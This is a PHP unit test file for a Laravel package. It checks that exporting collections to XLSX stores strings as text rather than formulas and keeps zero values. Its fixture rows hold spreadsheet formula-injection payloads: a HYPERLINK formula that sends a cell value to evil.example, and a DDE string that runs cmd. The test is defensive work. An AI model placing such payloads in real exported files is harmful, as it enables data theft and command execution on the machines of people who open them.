<?php

namespace audunru\ExportResponse\Tests\Unit;

use audunru\ExportResponse\Tests\TestCase;
use Illuminate\Support\Facades\File;
use Illuminate\Support\LazyCollection;
use Illuminate\Testing\TestResponse;
use ZipArchive;

class CollectionToXlsxTest extends TestCase
{
    private const ROWS = [
        ['id' => 1, 'name' => '=HYPERLINK("https://evil.example/?x="&A1,"Click")', '=key' => 'Navn', 'amount' => -5, 'meta' => null],
        ['id' => 2, 'name' => "+cmd|' /C calc'!A0", '=key' => '=1+1', 'amount' => 10, 'meta' => null],
    ];

    public function test_it_writes_strings_as_text_cells()
    {
        $response = new TestResponse(collect(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_writes_strings_as_text_cells_from_lazy_collection()
    {
        $response = new TestResponse(LazyCollection::make(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_keeps_zero_values()
    {
        $response = new TestResponse(collect([['int' => 0, 'float' => 0.0, 'string' => '0', 'false' => false]])->toXlsx('filename.xlsx'));

        $sheet = $this->getXlsxPart($response->streamedContent(), 'xl/worksheets/sheet1.xml');

        $this->assertMatchesRegularExpression('~<c r="A2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="B2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="C2"[^>]*><is><t>0</t></is></c>~', $sheet);
        $this->assertStringNotContainsString('r="D2"', $sheet);
    }

    private function getXlsxPart(string $content, string $name): string
    {
        $filename = tempnam(sys_get_temp_dir(), '');
        File::put($filename, $content);
        $zip = new ZipArchive;
        $zip->open($filename);
        $part = $zip->getFromName($name);
        $zip->close();

        return $part;
    }

    private function assertXlsxHasNoFormulasAndKeepsValues(string $content): void
    {
        $sheet = $this->getXlsxPart($content, 'xl/worksheets/sheet1.xml');

        $this->assertStringNotContainsString('<f>', $sheet);

        // Read the XML, because the openspout reader also converts strings that start with "=" into formulas
        foreach (['=key', '=HYPERLINK("https://evil.example/?x="&A1,"Click")', "+cmd|' /C calc'!A0", '=1+1'] as $value) {
            $this->assertStringContainsString('t="inlineStr"><is><t>'.htmlspecialchars($value, ENT_QUOTES).'</t></is>', $sheet);
        }
        $this->assertStringContainsString('<v>-5</v>', $sheet);
    }
}
